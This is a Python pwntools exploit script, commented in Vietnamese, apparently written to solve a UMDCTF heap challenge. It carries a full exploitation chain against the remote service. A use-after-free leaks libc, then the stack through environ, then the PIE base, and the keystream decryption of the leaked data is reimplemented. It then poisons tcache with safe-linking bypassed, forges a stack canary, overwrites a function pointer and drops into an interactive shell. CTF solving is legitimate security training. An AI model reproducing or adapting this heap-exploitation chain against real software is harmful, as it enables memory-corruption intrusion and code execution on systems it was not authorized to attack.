from pwn import *
import time

def exploit():
    # Đánh thẳng vào server CTF
    p = remote('challs.umdctf.io', 30304) # Sửa lại đúng port bạn đang đánh nhé
    
    # Offsets chuẩn cho thư viện glibc 2.35
    LIBC_MAIN_ARENA_OFFSET = 0x219ce0 # Đã bao gồm main_arena + 96
    LIBC_ENVIRON_OFFSET    = 0x221200
    
    def reserve(seat, size):
        p.sendlineafter(b"> ", b"1")
        p.sendlineafter(b"seat: ", str(seat).encode())
        p.sendlineafter(b"size: ", str(size).encode())
        p.recvuntil(b"reservation confirmed: ")
        addr = int(p.recvline().strip(), 16)
        return addr

    def cashout(seat):
        p.sendlineafter(b"> ", b"2")
        p.sendlineafter(b"seat: ", str(seat).encode())

    def update(seat, length, data):
        p.sendlineafter(b"> ", b"3")
        p.sendlineafter(b"seat: ", str(seat).encode())
        p.sendlineafter(b"length: ", str(length).encode())
        
        # Làm đầy Null-byte để không bị chặn read()
        if len(data) < length:
            data = data.ljust(length, b'\0')
            
        p.sendafter(b"data:\n", data)

    def inspect(seat):
        p.sendlineafter(b"> ", b"4")
        p.sendlineafter(b"seat: ", str(seat).encode())
        data = p.recvuntil(b"\n\n1) reserve", drop=True)
        return data

    def decrypt_inspect(seat, enc_data, printed_marker):
        uVar13_stack = printed_marker ^ 0x9ac90307
        bVar2 = (uVar13_stack ^ 0x7E) & 0xF
        uVar13_loop = ((bVar2 ^ seat) + 3) & 0xF
        uVar17 = uVar13_stack ^ 0x5a17c3d9
        
        dec_data = bytearray()
        uVar12 = 0
        for uVar14 in range(len(enc_data)):
            uVar3 = (uVar13_loop * 0x45d9f3b) ^ uVar17 ^ uVar12
            uVar3 &= 0xFFFFFFFF
            bVar8 = (uVar13_loop + uVar14) & 7
            
            rol = ((uVar3 << bVar8) | (uVar3 >> (32 - bVar8))) & 0xFFFFFFFF
            if bVar8 == 0:
                key_byte = uVar3 & 0xFF
            else:
                key_byte = rol & 0xFF
                
            dec_byte = enc_data[uVar14] ^ key_byte
            dec_data.append(dec_byte)
            uVar12 = (uVar12 + 0x9e37) & 0xFFFFFFFF
            
        return bytes(dec_data)

    p.recvuntil(b"table marker: ")
    printed_marker = int(p.recvline().strip(), 16)
    
    uVar13_stack = printed_marker ^ 0x9ac90307
    uVar17 = uVar13_stack ^ 0x5a17c3d9
    
    log.info(f"Printed Marker: {hex(printed_marker)}")
    chunks = {}

    log.info("Phase 1: Trigger UAF and Leak Libc")
    for i in range(8):
        chunks[i] = reserve(i, 384)
    chunks[8] = reserve(8, 128) 
    
    for i in range(8):
        cashout(i)
        
    enc_data = inspect(7)
    dec_data = decrypt_inspect(7, enc_data, printed_marker)
    
    libc_leak = u64(dec_data[:8])
    
    # BẢN VÁ LỖI LỆCH OFFSET
    libc_base = libc_leak - LIBC_MAIN_ARENA_OFFSET
    environ_addr = libc_base + LIBC_ENVIRON_OFFSET
    log.success(f"Libc Base: {hex(libc_base)}")
    log.success(f"Environ Addr: {hex(environ_addr)}")

    p.sendlineafter(b"> ", b"7")
    p.recvuntil(b"ledger settled.\n")
    log.success("Ledger settled! update() is now cleartext.")

    log.info("Phase 2: Leak Stack from Libc environ")
    chunks[9] = reserve(9, 128)
    chunks[10] = reserve(10, 128)
    
    cashout(9)
    cashout(10)
    
    pos_10 = chunks[10]
    
    update(10, 128, p64(environ_addr ^ (pos_10 >> 12)))
    
    chunks[11] = reserve(11, 128)
    chunks[12] = reserve(12, 128) 
    
    enc_env = inspect(12)
    dec_env = decrypt_inspect(12, enc_env, printed_marker)
    
    stack_leak = u64(dec_env[:8])
    log.success(f"Environ Stack Leak: {hex(stack_leak)}")

    # Khắc phục lỗi tràn/lệch bit cực độ:
    stack_base = stack_leak & ~0xFFFFFFFFF
    v15_addr = stack_base | (uVar13_stack << 4)
    
    # Bù trừ wrap-around nếu xảy ra tràn số stack
    if v15_addr > stack_leak + 0x800000000:
        v15_addr -= 0x1000000000
    elif v15_addr < stack_leak - 0x800000000:
        v15_addr += 0x1000000000
        
    log.success(f"Target v15 Stack Address: {hex(v15_addr)}")

    log.info("Phase 3: Poisoning Tcache to v15 fake chunk")
    chunks[13] = reserve(13, 128)
    chunks[14] = reserve(14, 128)
    
    cashout(13)
    cashout(14) 
    
    pos_14 = chunks[14]
    
    update(14, 128, p64(v15_addr ^ (pos_14 >> 12)))
    
    chunks[15] = reserve(15, 128)
    v15_chunk = reserve(0, 128)   

    log.info("Phase 4: Leaking PIE & Forging Canary")
    
    enc_v15 = inspect(0)
    dec_v15 = decrypt_inspect(0, enc_v15, printed_marker)
    
    # Vì v15_addr bị hụt mất 8 byte so với thực tế, mảng dữ liệu bị dịch đi 8 byte. 
    # Func ptr giờ sẽ nằm ở vị trí thứ 40 (thay vì 32)!
    pie_leak = u64(dec_v15[40:48])
    pie_base = pie_leak - 0x1B50
    win_addr = pie_base + 0x1B60
    log.success(f"PIE Base: {hex(pie_base)} | Win Addr: {hex(win_addr)}")

    # Giả mạo Canary chuẩn xác của The House
    new_canary = ((uVar17 << 32) ^ win_addr ^ 0x686f7573655f6564) & 0xffffffffffffffff
    
    # Payload: 8 bytes bù trừ do lệch địa chỉ + 32 bytes của v15 = 40 bytes padding chữ A
    payload = b"A" * 40 + p64(win_addr) + p64(new_canary)
    update(0, 128, payload)
    
    # Giải phóng 1 ghế để số giao dịch lẻ (Thỏa điều kiện mở khóa Payout)
    cashout(15)
    
    log.info("Pwn! Triggering payout backdoor...")
    p.sendlineafter(b"> ", b"6")
    p.interactive()

if __name__ == "__main__":
    exploit()